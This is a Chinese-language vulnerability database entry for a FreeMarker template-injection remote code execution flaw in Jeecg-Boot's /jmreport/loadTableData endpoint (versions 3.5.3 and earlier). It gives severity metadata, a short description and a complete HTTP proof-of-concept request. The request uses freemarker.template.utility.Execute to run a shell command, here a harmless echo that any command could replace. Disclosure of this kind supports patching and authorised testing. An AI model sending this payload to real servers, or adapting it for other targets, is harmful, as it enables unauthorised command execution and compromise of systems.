---
title: Jeecg-Boot /jeecg-boot/jmreport/loadTableData 远程代码执行漏洞
cve: ''
severity: 高危
type: 远程代码执行
vendor: jeecg
product: Jeecg
published: '2023-12-31'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/3b1f61b6-8995-46cb-ae7f-16a693ec4bf4
biupoc_url: https://poc.biu.life/ti/KDi8kl0Qw_c6EVVxWH6r1tXaQCPshdtzkWWezGfVWiW2niA0PdeXp1oPYygwXaZHHqDQSkcVKFCIYWQbY2jVsEZDoVyn36lAPiSaz0OIygvjOUWwHUI0CoExJgY
references: []
---

# Jeecg-Boot /jeecg-boot/jmreport/loadTableData 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KDi8kl0Qw_c6EVVxWH6r1tXaQCPshdtzkWWezGfVWiW2niA0PdeXp1oPYygwXaZHHqDQSkcVKFCIYWQbY2jVsEZDoVyn36lAPiSaz0OIygvjOUWwHUI0CoExJgY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程代码执行
- **影响产品**：Jeecg
- **收录日期**：2023-12-31
- **PoC 状态**：Public

## 描述

jeecg-boot是一款基于代码生成器的智能开发平台。 jeecg-boot 3.5.3及之前版本存在安全漏洞，该漏洞源于存在SSTI注入漏洞。攻击者可利用该漏洞通过特制的HTTP请求对/jmreport/loadTableData组件执行任意代码。

## PoC

```http
POST /jeecg-boot/jmreport/loadTableData HTTP/1.1
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 174
Content-Type: application/json;charset=UTF-8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/116.0

{"dbSource":"","sql":"select '<#assign value=\"freemarker.template.utility.Execute\"?new()>${value(\"echo 8888888888\")}'","tableName":"test_demo);","pageNo":1,"pageSize":10}
```

独立文件：[`pocs/2023/2023_jeecg-boot-jeecg-boot-jmreport-loadtabledata-远程代码执行漏洞.http`](../../pocs/2023/2023_jeecg-boot-jeecg-boot-jmreport-loadtabledata-远程代码执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/3b1f61b6-8995-46cb-ae7f-16a693ec4bf4
- 无
